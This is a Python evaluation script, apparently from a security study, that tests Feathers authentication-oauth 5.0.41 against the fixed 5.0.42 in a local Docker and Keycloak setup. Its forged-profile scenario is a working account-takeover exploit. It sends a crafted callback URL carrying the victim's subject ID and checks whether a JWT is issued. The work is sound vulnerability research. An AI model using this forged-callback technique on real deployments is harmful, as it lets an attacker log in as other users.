"""Unseen CVE 6: Feathers @feathersjs/authentication-oauth 5.0.41 (GHSA-wg9x-qfgw-pxhj) and 5.0.42 (fixed), unchanged
(clients/feathers). Scenarios: conforming; forged-profile: the victim has logged in once (outside the capture, so that
the account exists), then the attacker's browser, which started no flow, opens /oauth/keycloak/callback with a forged
profile naming the victim's subject. Prediction (PREDICTIONS.md, item 6): affected C22, C23; fixed C22; requirement C23.
Usage: python3 evaluation/feathers_eval.py [--smoke] [--reuse]"""
import json, os, subprocess, sys, time, urllib.parse, urllib.request
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import runner as R
RELEASES = ['5.0.41', '5.0.42']
SLUG, CID, PORT = 'feathers', 'msc-unseen-feathers', 5050
REDIRECTS = ['http://localhost:5050/oauth/keycloak/callback']
CB = '/oauth/keycloak/callback'

class Container:
    def __init__(self, name): self.name = name
    def terminate(self): subprocess.run(['docker', 'rm', '-f', self.name], capture_output=True)

def starter(rel):
    def start(d):
        name = 'msc-unseen-feathers-run'
        subprocess.run(['docker', 'rm', '-f', name], capture_output=True)
        env = {'CLIENT_ID': CID, 'CLIENT_SECRET': R.setup_realm.ENV['RP_CLIENT_SECRET'], 'JWT_SECRET': os.urandom(16).hex(),
               'HTTP_PROXY': 'http://host.docker.internal:8082', 'http_proxy': 'http://host.docker.internal:8082',
               'NO_PROXY': '', 'no_proxy': '', 'NODE_USE_ENV_PROXY': '1'}
        args = ['docker', 'run', '-d', '--name', name, '-p', f'{PORT}:5050', '-v', os.path.join(R.ROOT, 'clients', 'feathers', rel) + ':/app', '-w', '/app']
        for k, v in env.items(): args += ['-e', f'{k}={v}']
        subprocess.run(args + ['node:24-bookworm', 'node', 'app.js'], capture_output=True)
        time.sleep(2)
        return Container(name)
    return start

def victim_sub():
    tok = R.setup_realm.admin()
    _, users = R.setup_realm.call('GET', '/admin/realms/msc-study/users?exact=true&username=' + R.setup_realm.ENV['TEST_USER'], token=tok)
    return users[0]['id']

def forged(name, rel):
    """The run of the forged-profile scenario (the generic runner has no such scenario)."""
    d = os.path.join(R.ROOT, R.RUNS, name); os.makedirs(d, exist_ok=True)
    for f in ('events.jsonl', 'idp-events.json', 'browser.log'):
        if os.path.exists(os.path.join(d, f)): os.remove(os.path.join(d, f))
    cfg = R.logger_config(name, PORT, '/oauth/keycloak', [CB])
    json.dump(cfg, open(os.path.join(d, 'config.json'), 'w'), indent=1)
    for p in (8081, 8082, PORT): R.kill_port(p)
    c = starter(rel)(d); R.wait(PORT)
    setup = R.flow('--start', 'http://localhost:5050/oauth/keycloak', '--callback-path', CB, proxy=False)   # the victim's account
    log = 'victim login (not captured): ' + next((l for l in setup.stdout.splitlines() if l.startswith('outcome:')), 'none') + '\n'
    R.setup_realm.events(CID)
    proxy = subprocess.Popen([R.JAVA, '-cp', R.JAR, 'eu.fbk.msclogger.StandaloneProxy', f'{R.RUNS}/{name}/config.json'], cwd=R.ROOT,
                             stdout=open(os.path.join(d, 'proxy.log'), 'w'), stderr=subprocess.STDOUT)
    time.sleep(2)
    url = f'http://localhost:{PORT}{CB}?' + urllib.parse.urlencode({'profile[sub]': victim_sub(), 'profile[email]': 'victim@example.org'})
    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a): return None
    op = urllib.request.build_opener(urllib.request.ProxyHandler({'http': 'http://127.0.0.1:8081'}), NoRedirect)
    try:
        r = op.open(url, timeout=20); st, loc, body = r.status, r.headers.get('Location', ''), r.read()[:200]
    except urllib.error.HTTPError as e:
        st, loc, body = e.code, e.headers.get('Location', ''), e.read()[:200]
    granted = '#access_token=' in (loc or '') or b'accessToken' in body
    log += f'outcome: {st} {CB} ' + ('JWT issued for the victim' if granted else 'no token') + f' (Location {loc[:60]})\n'
    open(os.path.join(d, 'browser.log'), 'w').write(log)
    time.sleep(1)
    json.dump(R.setup_realm.events(CID), open(os.path.join(d, 'idp-events.json'), 'w'))
    c.terminate(); proxy.terminate()
    for p in (8081, 8082, PORT): R.kill_port(p)

R.check_frozen(); R.ensure_client(CID, REDIRECTS)
reps = 1 if '--smoke' in sys.argv else R.REPS
for rel in RELEASES:
    for sc in ('conforming', 'forged-profile'):
        for k in range(1, reps + 1):
            n = f'{SLUG}-{rel}-{sc}-{k}'
            if '--reuse' in sys.argv and os.path.exists(os.path.join(R.ROOT, R.RUNS, n, 'idp-events.json')): continue
            if sc == 'conforming':
                R.run(n, R.logger_config(n, PORT, '/oauth/keycloak', [CB]), starter(rel), PORT, sc, CID, 'http://localhost:5050/oauth/keycloak', CB)
            else:
                forged(n, rel)
strict, relaxed = R.models(SLUG, REDIRECTS)
R.summarize(SLUG, RELEASES, ['conforming', 'forged-profile'], strict, relaxed, 'C23')
